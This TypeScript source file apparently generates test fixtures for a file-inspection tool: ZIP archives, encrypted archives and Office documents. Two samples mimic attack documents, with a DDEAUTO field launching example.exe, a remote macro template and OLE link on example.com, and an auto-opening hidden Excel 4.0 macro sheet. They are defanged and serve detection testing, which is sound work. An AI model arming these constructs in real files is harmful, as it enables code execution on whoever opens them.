            ...u32(crc),
            ...u32(packed.length),
            ...u32(f.data.length),
            ...u16(name.length),
            ...u16(extra.length),
            ...u16(0),
            ...u16(0),
            ...u16(0),
            ...u32(f.mode ? f.mode * 65536 : f.name.endsWith('/') ? 0x10 : 0x20),
            ...u32(zip64 ? 0xffffffff : at),
            ...name,
            ...extra
        );
    }
    const end64 = zip64
        ? [
              ...text('PK\x06\x06'),
              ...u32(44),
              ...u32(0),
              ...u16(45),
              ...u16(45),
              ...u32(0),
              ...u32(0),
              ...u32(files.length),
              ...u32(0),
              ...u32(files.length),
              ...u32(0),
              ...u32(central.length),
              ...u32(0),
              ...u32(local.length),
              ...u32(0),
          ]
        : [];
    const locator = zip64 ? [...text('PK\x06\x07'), ...u32(0), ...u32(local.length + central.length), ...u32(0), ...u32(1)] : [];
    const note = text(comment);
    const end = [...text('PK\x05\x06'), ...u16(0), ...u16(0), ...u16(files.length), ...u16(files.length), ...u32(central.length), ...u32(local.length), ...u16(note.length), ...note];
    return bytes(prefix, local, central, end64, locator, end);
}

/** The sample ZIP: a stored file, one in Deflate, one imploded, a folder, a name in UTF-8, one with a descriptor. */
export function zipSample(options: { comment?: string; prefix?: number[]; zip64?: boolean } = { comment: 'Chimera sample archive' }): Uint8Array {
    const line = text('ZIP keeps each file whole, and lists them again at its end. ');
    return zipArchive(
        [
            { name: 'readme.txt', data: Uint8Array.from(text('Chimera sample ZIP.\r\n')) },
            { name: 'data/', data: new Uint8Array(0) },
            { name: 'data/deflated.txt', data: Uint8Array.from([...line, ...line]), method: 8 },
            { name: 'data/imploded.txt', data: Uint8Array.from([...line, ...line, ...line]), method: 10 },
            { name: 'Grüße.txt', data: Uint8Array.from(text('Hallo.\n')), utf8: true },
            { name: 'later.txt', data: Uint8Array.from(text('Sizes after the data.\n')), descriptor: true },
        ],
        options
    );
}

/** The sample ZIP of encrypted files, all with the password “chimera”: PKWARE's old cipher, and WinZip's AES. */
export function zipLockedSample(): Uint8Array {
    const line = Uint8Array.from(text('You found the password. '));
    return zipArchive([
        { name: 'readme.txt', data: Uint8Array.from(text('This file isn’t encrypted. The others are, with the password “chimera”.\n'.replace('’', "'").replace(/[“”]/g, '"'))) },
        { name: 'old-cipher.txt', data: line, password: 'chimera', method: 8 },
        { name: 'old-cipher-later.txt', data: line, password: 'chimera', descriptor: true },
        { name: 'aes-128.txt', data: line, password: 'chimera', aes: 1, ae1: true },
        { name: 'aes-256.txt', data: Uint8Array.from([...line, ...line, ...line]), password: 'chimera', aes: 3, method: 8 },
    ]);
}

const OOXML = 'http://schemas.openxmlformats.org';
/** An Office Open XML package: `parts` by name, each with its type when it isn't plain XML or relationships, and what each part uses. */
export function officePackage(
    parts: { name: string; type?: string; data: string | Uint8Array }[],
    related: Record<string, { type: string; target: string; external?: boolean }[]>,
    method: 0 | 8 = 8
): Uint8Array {
    const enc = new TextEncoder();
    const head = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\r\n';
    const types = parts.filter((p) => p.type).map((p) => `<Override PartName="/${p.name}" ContentType="${p.type}"/>`);
    const files: ZipFile[] = [
        {
            name: '[Content_Types].xml',
            data: enc.encode(
                `${head}<Types xmlns="${OOXML}/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Default Extension="png" ContentType="image/png"/>${types.join('')}</Types>`
            ),
            method,
        },
    ];
    for (const [source, list] of Object.entries(related)) {
        const at = source.lastIndexOf('/') + 1;
        const lines = list.map(
            (r, i) =>
                `<Relationship Id="rId${i + 1}" Type="${r.type.includes('/') ? r.type : `${OOXML}/officeDocument/2006/relationships/${r.type}`}" Target="${r.target}"${r.external ? ' TargetMode="External"' : ''}/>`
        );
        files.push({
            name: `${source.slice(0, at)}_rels/${source.slice(at)}.rels`,
            data: enc.encode(`${head}<Relationships xmlns="${OOXML}/package/2006/relationships">${lines.join('')}</Relationships>`),
            method,
        });
    }
    for (const p of parts) files.push({ name: p.name, data: typeof p.data === 'string' ? enc.encode(head + p.data) : p.data, method });
    return zipArchive(files);
}

const WORD_TYPES = 'application/vnd.openxmlformats-officedocument.wordprocessingml.';
export interface WordSample {
    /** What's in w:body. */
    body: string;
    /** Parts the document uses, by what for: their XML, or their bytes. */
    parts?: { rel: string; name: string; data: string | Uint8Array; type?: string }[];
    /** Places outside it, after those. */
    outside?: { rel: string; target: string }[];
    /** Its main part's type, when it isn't a plain document's. */
    type?: string;
    core?: string;
    /** What its parts use themselves, by the part. */
    more?: Parameters<typeof officePackage>[1];
}
/** A Word document around `body`: its parts are rId1 on, in order, then what's outside it. */
export function wordDocument({ body, parts = [], outside = [], type = `${WORD_TYPES}document.main+xml`, core = '', more = {} }: WordSample): Uint8Array {
    const spaces = `xmlns:w="${OOXML}/wordprocessingml/2006/main" xmlns:r="${OOXML}/officeDocument/2006/relationships"`;
    const kinds: Record<string, string> = Object.fromEntries(['styles', 'numbering', 'footnotes', 'endnotes', 'comments', 'header', 'footer', 'settings'].map((k) => [k, `${WORD_TYPES}${k}+xml`]));
    return officePackage(
        [
            {
                name: 'docProps/core.xml',
                type: 'application/vnd.openxmlformats-package.core-properties+xml',
                data: `<cp:coreProperties xmlns:cp="${OOXML}/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/">${core}</cp:coreProperties>`,
            },
            {
                name: 'word/document.xml',
                type,
                data: `<w:document ${spaces} xmlns:wp="${OOXML}/drawingml/2006/wordprocessingDrawing" xmlns:a="${OOXML}/drawingml/2006/main" xmlns:pic="${OOXML}/drawingml/2006/picture"><w:body>${body}</w:body></w:document>`,
            },
            ...parts.map((p) => ({ name: `word/${p.name}`, type: p.type ?? kinds[p.rel], data: typeof p.data === 'string' ? p.data.replace(/^<w:\w+/, (tag) => `${tag} ${spaces}`) : p.data })),
        ],
        {
            '': [
                { type: 'officeDocument', target: 'word/document.xml' },
                { type: `${OOXML}/package/2006/relationships/metadata/core-properties`, target: 'docProps/core.xml' },
            ],
            'word/document.xml': [...parts.map((p) => ({ type: p.rel, target: p.name })), ...outside.map((o) => ({ type: o.rel, target: o.target, external: true }))],
            ...more,
        }
    );
}

const wordRun = (s: string, look = '') => `<w:r>${look ? `<w:rPr>${look}</w:rPr>` : ''}<w:t xml:space="preserve">${s}</w:t></w:r>`;
const wordPara = (inside: string, look = '') => `<w:p>${look ? `<w:pPr>${look}</w:pPr>` : ''}${inside}</w:p>`;

/** The sample Word document: styles, a list, a table with merged cells, a picture, a link, a footnote, a header, a comment, a tracked change and hidden text. */
export function wordSample(): Uint8Array {
    const level = (at: number, format: string, pattern: string) =>
        `<w:lvl w:ilvl="${at}"><w:start w:val="1"/><w:numFmt w:val="${format}"/><w:lvlText w:val="${pattern}"/><w:pPr><w:ind w:left="${720 * (at + 1)}" w:hanging="360"/></w:pPr></w:lvl>`;
    const item = (at: number, s: string) => wordPara(wordRun(s), `<w:numPr><w:ilvl w:val="${at}"/><w:numId w:val="1"/></w:numPr>`);
    const cell = (inside: string, look = '') => `<w:tc><w:tcPr><w:tcW w:w="2880" w:type="dxa"/>${look}</w:tcPr>${inside}</w:tc>`;
    const edge = (side: string) => `<w:${side} w:val="single" w:sz="4" w:space="0" w:color="auto"/>`;
    const by = 'w:author="Chimera" w:date="2026-12-30T12:00:00Z"';
    return wordDocument({
        core: '<dc:title>A sample document</dc:title><dc:creator>Chimera</dc:creator><dcterms:created>2026-12-30T12:00:00Z</dcterms:created>',
        body: [
            wordPara(wordRun('A sample document'), '<w:pStyle w:val="Heading1"/>'),
            wordPara(
                `${wordRun('Plain, ')}${wordRun('bold', '<w:b/>')}${wordRun(', ')}${wordRun('italic', '<w:i/>')}${wordRun(' and ')}${wordRun('red', '<w:color w:val="C00000"/>')}${wordRun(' text, and a ')}<w:hyperlink r:id="rId7">${wordRun('link', '<w:color w:val="0563C1"/><w:u w:val="single"/>')}</w:hyperlink>${wordRun('.')}<w:r><w:rPr><w:vertAlign w:val="superscript"/></w:rPr><w:footnoteReference w:id="1"/></w:r>`
            ),
            item(0, 'First'),
            item(1, 'Inside the first'),
            item(1, 'Also inside'),
            item(0, 'Second'),
            `<w:tbl><w:tblPr><w:tblBorders>${['top', 'left', 'bottom', 'right', 'insideH', 'insideV'].map(edge).join('')}</w:tblBorders></w:tblPr><w:tblGrid><w:gridCol w:w="2880"/><w:gridCol w:w="2880"/><w:gridCol w:w="2880"/></w:tblGrid>`,
            `<w:tr>${cell(wordPara(wordRun('Two rows')), '<w:vMerge w:val="restart"/>')}${cell(wordPara(wordRun('Two columns')), '<w:gridSpan w:val="2"/><w:shd w:val="clear" w:color="auto" w:fill="1F3864"/>')}</w:tr>`,
            `<w:tr>${cell(wordPara(''), '<w:vMerge/>')}${cell(wordPara(wordRun('One')))}${cell(wordPara(wordRun('Two')))}</w:tr></w:tbl>`,
            wordPara(
                `<w:r><w:drawing><wp:inline><wp:extent cx="609600" cy="609600"/><wp:docPr id="1" name="Picture 1"/><a:graphic><a:graphicData uri="${OOXML}/drawingml/2006/picture"><pic:pic><pic:nvPicPr><pic:cNvPr id="1" name="image1.png"/><pic:cNvPicPr/></pic:nvPicPr><pic:blipFill><a:blip r:embed="rId6"/><a:stretch><a:fillRect/></a:stretch></pic:blipFill><pic:spPr><a:xfrm><a:off x="0" y="0"/><a:ext cx="609600" cy="609600"/></a:xfrm><a:prstGeom prst="rect"><a:avLst/></a:prstGeom></pic:spPr></pic:pic></a:graphicData></a:graphic></wp:inline></w:drawing></w:r>`
            ),
            wordPara(
                `${wordRun('Changed: ')}<w:del w:id="1" ${by}><w:r><w:delText>the old words</w:delText></w:r></w:del><w:ins w:id="2" ${by}>${wordRun('the new words')}</w:ins>${wordRun('.')}${wordRun(' Not meant to be seen.', '<w:vanish/>')}<w:r><w:commentReference w:id="0"/></w:r>`
            ),
            '<w:sectPr><w:headerReference w:type="default" r:id="rId4"/><w:pgSz w:w="12240" w:h="15840"/></w:sectPr>',
        ].join(''),
        parts: [
            {
                rel: 'styles',
                name: 'styles.xml',
                data: '<w:styles><w:docDefaults><w:rPrDefault><w:rPr><w:rFonts w:ascii="Calibri" w:hAnsi="Calibri"/><w:sz w:val="22"/></w:rPr></w:rPrDefault><w:pPrDefault><w:pPr><w:spacing w:after="160"/></w:pPr></w:pPrDefault></w:docDefaults><w:style w:type="paragraph" w:default="1" w:styleId="Normal"><w:name w:val="Normal"/></w:style><w:style w:type="paragraph" w:styleId="Heading1"><w:name w:val="heading 1"/><w:basedOn w:val="Normal"/><w:rPr><w:b/><w:color w:val="2F5496"/><w:sz w:val="32"/></w:rPr></w:style></w:styles>',
            },
            {
                rel: 'numbering',
                name: 'numbering.xml',
                data: `<w:numbering><w:abstractNum w:abstractNumId="0">${level(0, 'decimal', '%1.')}${level(1, 'lowerLetter', '%1.%2)')}</w:abstractNum><w:num w:numId="1"><w:abstractNumId w:val="0"/></w:num></w:numbering>`,
            },
            {
                rel: 'footnotes',
                name: 'footnotes.xml',
                data: `<w:footnotes><w:footnote w:type="separator" w:id="-1">${wordPara('<w:r><w:separator/></w:r>')}</w:footnote><w:footnote w:id="1">${wordPara(`<w:r><w:footnoteRef/></w:r>${wordRun(' At the foot of the page.')}`)}</w:footnote></w:footnotes>`,
            },
            { rel: 'header', name: 'header1.xml', data: `<w:hdr>${wordPara(wordRun('Chimera sample'))}</w:hdr>` },
            { rel: 'comments', name: 'comments.xml', data: `<w:comments><w:comment w:id="0" ${by}>${wordPara(wordRun('Is this right?'))}</w:comment></w:comments>` },
            { rel: 'image', name: 'media/image1.png', data: png(64, 64, (x, y) => [x * 4, y * 4, 255 - (x + y) * 2]) },
        ],
        outside: [{ rel: 'hyperlink', target: 'https://example.com/' }],
    });
}

/** A Word document with macros, its template on a web server, a DDE field and an object linked to one: what documents made to attack have. */
export function wordMacroSample(): Uint8Array {
    const code = (kind: string) => `<w:r><w:fldChar w:fldCharType="${kind}"/></w:r>`;
    return wordDocument({
        type: 'application/vnd.ms-word.document.macroEnabled.main+xml',
        body: wordPara(
            `${wordRun('Enable content to see this document.')}${code('begin')}<w:r><w:instrText xml:space="preserve"> DDEAUTO c:\\\\example.exe "" </w:instrText></w:r>${code('separate')}${wordRun('!')}${code('end')}`
        ),
        parts: [
            {
                rel: 'http://schemas.microsoft.com/office/2006/relationships/vbaProject',
                name: 'vbaProject.bin',
                type: 'application/vnd.ms-office.vbaProject',
                data: compoundFile(vbaProject(VBA_MODULES)),
            },
            { rel: 'settings', name: 'settings.xml', data: '<w:settings><w:attachedTemplate r:id="rId1"/></w:settings>' },
        ],
        outside: [{ rel: 'oleObject', target: 'http://example.com/page.html!' }],
        more: { 'word/settings.xml': [{ type: 'attachedTemplate', target: 'http://example.com/template.dotm', external: true }] },
    });
}

const EXCEL_TYPES = 'application/vnd.openxmlformats-officedocument.spreadsheetml.';
export interface ExcelSample {
    sheets: { name: string; /** What's in the sheet's part. */ body: string; state?: string; macros?: boolean; uses?: { type: string; target: string; external?: boolean }[] }[];
    strings?: string[];
    /** Number formats and cell formats: what's in the styles' part. */
    styles?: string;
    /** What the workbook's part has after its sheets. */
    book?: string;
    /** Parts the workbook uses, after its sheets, strings and styles. */
    parts?: { rel: string; name: string; data: string | Uint8Array; type?: string; uses?: { type: string; target: string; external?: boolean }[] }[];
    /** Parts only a sheet uses. */
    others?: { name: string; data: string | Uint8Array; type?: string; uses?: { type: string; target: string; external?: boolean }[] }[];
    type?: string;
}
/** An Excel workbook: its sheets are rId1 on, in order, then its text, its styles, and `parts`. */
export function excelPackage({ sheets, strings = [], styles = '', book = '', parts = [], others = [], type = `${EXCEL_TYPES}sheet.main+xml` }: ExcelSample): Uint8Array {
    const spaces = `xmlns="${OOXML}/spreadsheetml/2006/main" xmlns:r="${OOXML}/officeDocument/2006/relationships"`;
    const spaced = (data: string | Uint8Array) => (typeof data === 'string' ? data.replace(/^<[\w:]+/, (tag) => `${tag} ${spaces}`) : data);
    const sheetFile = (i: number) => (sheets[i].macros ? `macrosheets/sheet${i + 1}.xml` : `worksheets/sheet${i + 1}.xml`);
    return officePackage(
        [
            {
                name: 'xl/workbook.xml',
                type,
                data: `<workbook ${spaces}>${book.startsWith('<workbookPr') ? book.slice(0, book.indexOf('/>') + 2) : ''}<sheets>${sheets
                    .map((s, i) => `<sheet name="${s.name}" sheetId="${i + 1}"${s.state ? ` state="${s.state}"` : ''} r:id="rId${i + 1}"/>`)
                    .join('')}</sheets>${book.startsWith('<workbookPr') ? book.slice(book.indexOf('/>') + 2) : book}</workbook>`,
            },
            ...sheets.map((s, i) => ({
                name: `xl/${sheetFile(i)}`,
                type: s.macros ? 'application/vnd.ms-excel.macrosheet+xml' : `${EXCEL_TYPES}worksheet+xml`,
                data: s.macros ? `<xm:macrosheet xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main" ${spaces}>${s.body}</xm:macrosheet>` : `<worksheet ${spaces}>${s.body}</worksheet>`,
            })),
            { name: 'xl/sharedStrings.xml', type: `${EXCEL_TYPES}sharedStrings+xml`, data: `<sst ${spaces}>${strings.map((s) => `<si>${s.startsWith('<') ? s : `<t>${s}</t>`}</si>`).join('')}</sst>` },
            { name: 'xl/styles.xml', type: `${EXCEL_TYPES}styles+xml`, data: `<styleSheet ${spaces}>${styles}</styleSheet>` },
            ...parts.map((p) => ({ name: `xl/${p.name}`, type: p.type, data: spaced(p.data) })),
            ...others.map((p) => ({ name: `xl/${p.name}`, type: p.type, data: spaced(p.data) })),
        ],
        {
            '': [{ type: 'officeDocument', target: 'xl/workbook.xml' }],
            'xl/workbook.xml': [
                ...sheets.map((s, i) => ({ type: s.macros ? 'http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet' : 'worksheet', target: sheetFile(i) })),
                { type: 'sharedStrings', target: 'sharedStrings.xml' },
                { type: 'styles', target: 'styles.xml' },
                ...parts.map((p) => ({ type: p.rel, target: p.name })),
            ],
            ...Object.fromEntries(sheets.flatMap((s, i) => (s.uses ? [[`xl/${sheetFile(i)}`, s.uses]] : []))),
            ...Object.fromEntries([...parts, ...others].flatMap((p) => (p.uses ? [[`xl/${p.name}`, p.uses]] : []))),
        }
    );
}

/** The sample's styles: as it is, a date, money, a percentage. */
const EXCEL_LOOKS =
    '<numFmts count="1"><numFmt numFmtId="164" formatCode="&quot;$&quot;#,##0.00"/></numFmts><fonts count="1"><font><sz val="11"/><name val="Calibri"/></font></fonts><fills count="2"><fill><patternFill patternType="none"/></fill><fill><patternFill patternType="gray125"/></fill></fills><borders count="1"><border><left/><right/><top/><bottom/><diagonal/></border></borders><cellStyleXfs count="1"><xf numFmtId="0" fontId="0" fillId="0" borderId="0"/></cellStyleXfs><cellXfs count="4"><xf numFmtId="0" fontId="0" fillId="0" borderId="0" xfId="0"/><xf numFmtId="14" fontId="0" fillId="0" borderId="0" xfId="0" applyNumberFormat="1"/><xf numFmtId="164" fontId="0" fillId="0" borderId="0" xfId="0" applyNumberFormat="1"/><xf numFmtId="9" fontId="0" fillId="0" borderId="0" xfId="0" applyNumberFormat="1"/></cellXfs>';

/** The sample Excel workbook: text, numbers, dates and money, a formula shared down a column, one with no result saved, a name, a link, a comment, a picture, and a hidden sheet. */
export function excelSample(): Uint8Array {
    const text = (cell: string, i: number) => `<c r="${cell}" t="s"><v>${i}</v></c>`;
    const line = (row: number, name: number, day: number, count: number, price: number, formula: string) =>
        `<row r="${row}">${text(`A${row}`, name)}<c r="B${row}" s="1"><v>${day}</v></c><c r="C${row}"><v>${count}</v></c><c r="D${row}" s="2"><v>${price}</v></c><c r="E${row}" s="2">${formula}<v>${count * price}</v></c></row>`;
    return excelPackage({
        strings: ['Item', 'Day', 'Count', 'Price', 'Total', '<r><t>Blue</t></r><r><rPr><b/></rPr><t xml:space="preserve"> paper</t></r>', 'Ink', 'Pens', 'Tax', 'Hidden from the list of sheets'],
        styles: EXCEL_LOOKS,
        sheets: [
            {
                name: 'Orders',
                body: `<cols><col min="6" max="6" width="9" hidden="1"/></cols><sheetData><row r="1">${['A1', 'B1', 'C1', 'D1', 'E1'].map(text).join('')}</row>${line(2, 5, 46386, 3, 12.5, '<f t="shared" ref="E2:E4" si="0">C2*$D2</f>')}${line(3, 6, 46387, 2, 8.25, '<f t="shared" si="0"/>')}${line(4, 7, 46388, 10, 1.5, '<f t="shared" si="0"/>')}<row r="6">${text('A6', 8)}<c r="D6" s="3"><f>Rates!B1</f><v>0.2</v></c><c r="E6" s="2"><f>SUM(E2:E4)*Tax</f><v>13.8</v></c><c r="F6"><f>E6&gt;10</f></c></row></sheetData><hyperlinks><hyperlink ref="A2" r:id="rId1"/></hyperlinks><drawing r:id="rId2"/>`,
                uses: [
                    { type: 'hyperlink', target: 'https://example.com/paper', external: true },
                    { type: 'drawing', target: '../drawings/drawing1.xml' },
                    { type: 'comments', target: '../comments1.xml' },
                ],
            },
            { name: 'Rates', state: 'hidden', body: `<sheetData><row r="1">${text('A1', 9)}<c r="B1" s="3"><v>0.2</v></c></row></sheetData>` },
        ],
        book: '<definedNames><definedName name="Tax">Rates!$B$1</definedName></definedNames>',
        others: [
            {
                name: 'comments1.xml',
                data: '<comments><authors><author>Chimera</author></authors><commentList><comment ref="C4" authorId="0"><text><r><t>Enough for the year?</t></r></text></comment></commentList></comments>',
            },
            {
                name: 'drawings/drawing1.xml',
                data: `<xdr:wsDr xmlns:xdr="${OOXML}/drawingml/2006/spreadsheetDrawing" xmlns:a="${OOXML}/drawingml/2006/main"><xdr:oneCellAnchor><xdr:from><xdr:col>6</xdr:col><xdr:colOff>0</xdr:colOff><xdr:row>1</xdr:row><xdr:rowOff>0</xdr:rowOff></xdr:from><xdr:ext cx="609600" cy="609600"/><xdr:pic><xdr:nvPicPr><xdr:cNvPr id="2" name="Picture 1" descr="Colors blending"/><xdr:cNvPicPr/></xdr:nvPicPr><xdr:blipFill><a:blip r:embed="rId1"/><a:stretch><a:fillRect/></a:stretch></xdr:blipFill><xdr:spPr><a:prstGeom prst="rect"><a:avLst/></a:prstGeom></xdr:spPr></xdr:pic><xdr:clientData/></xdr:oneCellAnchor></xdr:wsDr>`,
                uses: [{ type: 'image', target: '../media/image1.png' }],
            },
            { name: 'media/image1.png', data: png(64, 64, (x, y) => [x * 4, y * 4, 255 - (x + y) * 2]) },
        ],
    });
}

/** A workbook made as ones to attack are: a sheet of Excel 4.0 macros only a macro can show, that runs when it's opened, and data asked of another program. */
export function excelMacroSample(): Uint8Array {
    return excelPackage({
        type: 'application/vnd.ms-excel.sheet.macroEnabled.main+xml',
        strings: ['Enable content to see this workbook.'],
        sheets: [
            { name: 'Sheet1', body: '<sheetData><row r="1"><c r="A1" t="s"><v>0</v></c></row><row r="2"><c r="A2"><f>[1]!A0</f><v>0</v></c></row></sheetData>' },
            {
                name: 'Macro1',
                state: 'veryHidden',
                macros: true,
                body: '<sheetData><row r="1"><c r="A1" t="b"><f>ALERT("This would have been a program")</f><v>0</v></c></row><row r="2"><c r="A2" t="b"><f>HALT()</f><v>0</v></c></row></sheetData>',
            },
        ],
        book: '<externalReferences><externalReference r:id="rId5"/></externalReferences><definedNames><definedName name="_xlnm.Auto_Open" hidden="1">Macro1!$A$1</definedName></definedNames>',
        parts: [
            {
                rel: 'externalLink',
                name: 'externalLinks/externalLink1.xml',
                type: `${EXCEL_TYPES}externalLink+xml`,
                data: '<externalLink><ddeLink ddeService="example" ddeTopic="nothing"><ddeItems><ddeItem name="A0"/></ddeItems></ddeLink></externalLink>',
            },
        ],
    });
}

export interface BinarySample {
    /** Each sheet's records, between those that start and end it. */
    sheets: { name: string; state?: 0 | 1 | 2; records: number[][]; uses?: { type: string; target: string; external?: boolean }[] }[];
    /** The workbook's records after its sheets. */
    book?: number[][];
    /** The shared text, plain or a record's values. */
    strings?: (string | number[])[];
    styles?: number[][];
    parts?: { rel: string; name: string; data: Uint8Array; type: string; uses?: { type: string; target: string; external?: boolean }[] }[];
    /** Parts only a sheet uses. */
    others?: { name: string; data: Uint8Array; type: string }[];
}
/** An Excel binary workbook: as excelPackage's, its sheets are rId1 on, then its text, its styles, and `parts`. */
export function binaryPackage({ sheets, book = [], strings = [], styles = [], parts = [], others = [] }: BinarySample): Uint8Array {
    const type = (kind: string) => `application/vnd.ms-excel.${kind}`;
    return officePackage(
        [
            {
                name: 'xl/workbook.bin',
                type: type('sheet.binary.macroEnabled.main'),
                data: binaryPart(rec(131), rec(143), ...sheets.map((s, i) => rec(156, w32(s.state ?? 0, i + 1), wide(`rId${i + 1}`), wide(s.name))), rec(144), ...book, rec(132)),
            },
            ...sheets.map((s, i) => ({ name: `xl/worksheets/sheet${i + 1}.bin`, type: type('worksheet'), data: binaryPart(rec(129), ...s.records, rec(130)) })),
            {
                name: 'xl/sharedStrings.bin',
                type: type('sharedStrings'),
                data: binaryPart(rec(159, w32(strings.length, strings.length)), ...strings.map((s) => rec(19, typeof s === 'string' ? [0, ...wide(s)] : s)), rec(160)),
            },
            { name: 'xl/styles.bin', type: type('styles'), data: binaryPart(rec(278), ...styles, rec(279)) },
            ...parts.map((p) => ({ name: `xl/${p.name}`, type: p.type, data: p.data })),
            ...others.map((p) => ({ name: `xl/${p.name}`, type: p.type, data: p.data })),
        ],
        {
            '': [{ type: 'officeDocument', target: 'xl/workbook.bin' }],
            'xl/workbook.bin': [
                ...sheets.map((_, i) => ({ type: 'worksheet', target: `worksheets/sheet${i + 1}.bin` })),
                { type: 'sharedStrings', target: 'sharedStrings.bin' },
                { type: 'styles', target: 'styles.bin' },
                ...parts.map((p) => ({ type: p.rel, target: p.name })),
            ],
            ...Object.fromEntries(sheets.flatMap((s, i) => (s.uses ? [[`xl/worksheets/sheet${i + 1}.bin`, s.uses]] : []))),
            ...Object.fromEntries(parts.flatMap((p) => (p.uses ? [[`xl/${p.name}`, p.uses]] : []))),
        }
    );
}

/** The sample's styles, as EXCEL_LOOKS has them: as it is, a date, money, a percentage. */
export const BINARY_LOOKS = (() => {
    const font = (weight: number) => rec(43, w16(220, 0, weight, 0), w8(0, 2, 0, 0), w8(1, 0x40, 0, 0, 0, 0, 0, 0), w8(0), wide('Calibri'));
    const fill = (pattern: number) => rec(45, w32(pattern), w8(3, 0x40, 0, 0, 0, 0, 0, 0xff), w8(3, 0x41, 0, 0, 0xff, 0xff, 0xff, 0xff), new Array<number>(48).fill(0));
    const format = (parent: number, number: number) => rec(47, w16(parent, number, 0, 0, 0), w8(0, 0), w16(0x1010, number ? 1 : 0));
    const side = [0, 0, 1, 0, 0, 0, 0, 0, 0, 0];
    return [
        ...[rec(615, w32(1)), rec(44, w16(164), wide('"$"#,##0.00')), rec(616)],
        ...[rec(611, w32(2)), font(400), font(700), rec(612)],
        ...[rec(603, w32(2)), fill(0), fill(17), rec(604)],
        ...[rec(613, w32(1)), rec(46, [0], side, side, side, side, side), rec(614)],
        ...[rec(626, w32(1)), format(0xffff, 0), rec(627)],
        ...[rec(617, w32(4)), ...[0, 14, 164, 9].map((f) => format(0, f)), rec(618)],
        ...[rec(619, w32(1)), rec(48, w32(0), w16(1), w8(0, 0xff), wide('Normal')), rec(620)],
    ];
})();

/** The sample Excel binary workbook: what's in excelSample's sheets, as records. */
export function excelBinarySample(): Uint8Array {
    const line = (row: number, name: number, day: number, count: number, price: number) => [
        cell.row(row),
        cell.text(0, name),
        cell.whole(1, day, 1),
        cell.whole(2, count),
        cell.number(3, price, 2),
        cell.formula(4, count * price, shares(1, 4), 2),
    ];
    const [first, ...others] = [line(1, 5, 46386, 3, 12.5), line(2, 6, 46387, 2, 8.25), line(3, 7, 46388, 10, 1.5)];
    // The sheet, a cell, and what's new about it: that it's on another sheet from the one before, for each formula.
    const chain = (sheet: number, row: number, col: number) => rec(63, w32(sheet, row, col), w8(0));
    return binaryPackage({
        strings: ['Item', 'Day', 'Count', 'Price', 'Total', [1, ...wide('Blue paper'), ...w32(1), ...w16(4, 1)], 'Ink', 'Pens', 'Tax', 'Hidden from the list of sheets'],
        styles: BINARY_LOOKS,
        sheets: [
            {
                name: 'Orders',
                records: [
                    rec(148, w32(0, 5, 0, 5)),
                    rec(390),
                    rec(60, w32(5, 5, 9 * 256, 0), w16(1)),
                    rec(391),
                    rec(145),
                    cell.row(0),
                    ...[0, 1, 2, 3, 4].map((i) => cell.text(i, i)),
                    ...first,
                    shared(1, 3, 4, 4, [...ptg.off(0, -2), 0x4c, ...w32(0), ...w16(3 | 0x8000), ...ptg.times]),
                    ...others.flat(),
                    cell.row(5),
                    cell.text(0, 8),
                    cell.formula(3, 0.2, formula(ptg.sheet(0, 0, 1)), 3),
                    cell.formula(4, 13.8, formula([...ptg.range(1, 3, 4, 4), ...ptg.funcOf(1, 4), ...ptg.name(1), ...ptg.times]), 2),
                    cell.formulaTrue(5, formula([...ptg.cell(5, 4), ...ptg.int(10), ...ptg.more])),
                    rec(146),
                    rec(494, w32(1, 1, 0, 0), wide('rId1'), wide(''), wide('Where it’s from'), wide('')),
                    rec(476, ...[0.7, 0.7, 0.75, 0.75, 0.3, 0.3].map(wf64)),
                ],
                uses: [
                    { type: 'hyperlink', target: 'https://example.com/paper', external: true },
                    { type: 'comments', target: '../comments1.bin' },
                ],
            },
            { name: 'Rates', state: 1, records: [rec(148, w32(0, 0, 0, 1)), rec(145), cell.row(0), cell.text(0, 9), cell.number(1, 0.2, 3), rec(146)] },
        ],
        book: [...[rec(353), rec(357), rec(362, w32(1, 0, 1, 1)), rec(354)], rec(39, w32(0), w8(0), w32(0xffffffff), wide('Tax'), formula([0x3a, ...w16(0), ...w32(0), ...w16(1)]), w32(0xffffffff))],
        parts: [
            {
                rel: 'calcChain',
                name: 'calcChain.bin',
                type: 'application/vnd.ms-excel.calcChain',
                data: binaryPart(rec(528), ...[1, 2, 3].map((row) => chain(1, row, 4)), chain(1, 5, 3), chain(1, 5, 4), chain(1, 5, 5), rec(529)),
            },
        ],
        others: [
            {
                name: 'comments1.bin',
                type: 'application/vnd.ms-excel.comments',
                data: binaryPart(
                    ...[rec(628), rec(630), rec(632, wide('Chimera')), rec(631), rec(633)],
                    ...[rec(635, w32(0, 3, 3, 2, 2), new Array<number>(16).fill(0)), rec(637, [0], wide('Enough for the year?')), rec(636)],
                    ...[rec(634), rec(629)]
                ),
            },
        ],
    });
}

const DECK_TYPES = 'application/vnd.openxmlformats-officedocument.presentationml.';
const DECK_SPACES = `xmlns:p="${OOXML}/presentationml/2006/main" xmlns:a="${OOXML}/drawingml/2006/main" xmlns:r="${OOXML}/officeDocument/2006/relationships" xmlns:mc="${OOXML}/markup-compatibility/2006" xmlns:c="${OOXML}/drawingml/2006/chart" xmlns:dgm="${OOXML}/drawingml/2006/diagram" xmlns:p14="http://schemas.microsoft.com/office/powerpoint/2010/main"`;
export interface DeckSlide {
    /** What's in its shape tree. */
    shapes: string;
    /** Attributes of p:sld. */
    attributes?: string;
    background?: string;
    /** After its p:cSld. */
    after?: string;
    /** What the speaker's notes say, a paragraph each. */
    notes?: string[];
    /** What it uses, from rId2 on. */
    uses?: { rel: string; target: string; external?: boolean }[];
}
export interface DeckSample {
    slides: DeckSlide[];
    /** In p:presentation, after the slides' size. */
    deck?: string;
    /** The layout's shapes and the master's, in place of the usual placeholders. */
    layout?: string;
    master?: string;
    masterBackground?: string;
    fills?: string;
    parts?: { name: string; data: string | Uint8Array; type?: string }[];
    /** What the presentation's own part uses besides, from rId3 on. */
    uses?: { rel: string; target: string }[];
    more?: Parameters<typeof officePackage>[1];
    type?: string;
}
/** A shape's place, in points. */
